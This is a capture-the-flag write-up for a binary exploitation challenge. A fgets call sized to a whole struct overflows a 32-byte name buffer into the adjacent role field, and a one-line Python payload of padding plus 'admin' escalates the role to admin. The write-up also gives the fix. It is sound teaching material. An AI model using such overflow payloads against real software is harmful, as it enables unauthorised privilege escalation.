# 1.4.1 – Rollebytte

**Category:** Binary Exploitation  
**Tools:** Python, Netcat

## Objective

Exploit a vulnerability in the provided C program to change the assigned role from `bruker` (user) to `admin`.

## Source Code Analysis

The provided source code contained the following structure:

```c
struct bruker {
    char navn[32];
    char rolle[8];
};
```

The program used `fgets()` to read user input:

```c
fgets(b.navn, sizeof(struct bruker), stdin);
```

The vulnerability occurred because `navn` only had space for 32 bytes, while `sizeof(struct bruker)` returned 40 bytes.

This allowed input to overflow from the `navn` buffer into the adjacent `rolle` field.

## Solution

I constructed a payload containing 32 padding characters followed by `admin`.

```bash
python3 -c 'print("A"*32 + "admin")' | ./rollebytte
```

The first 32 characters filled the `navn` buffer, while the remaining characters overwrote the `rolle` field.

After successfully testing the payload locally, I sent the same input to the remote challenge service using Netcat.

The role was successfully changed to `admin`, allowing the flag to be recovered.

## Mitigation

The vulnerability could be prevented by using the actual size of the destination buffer:

```c
fgets(b.navn, sizeof(b.navn), stdin);
```

## Flag

[FLAG REDACTED]

---

[Back to overview](../../README.md)
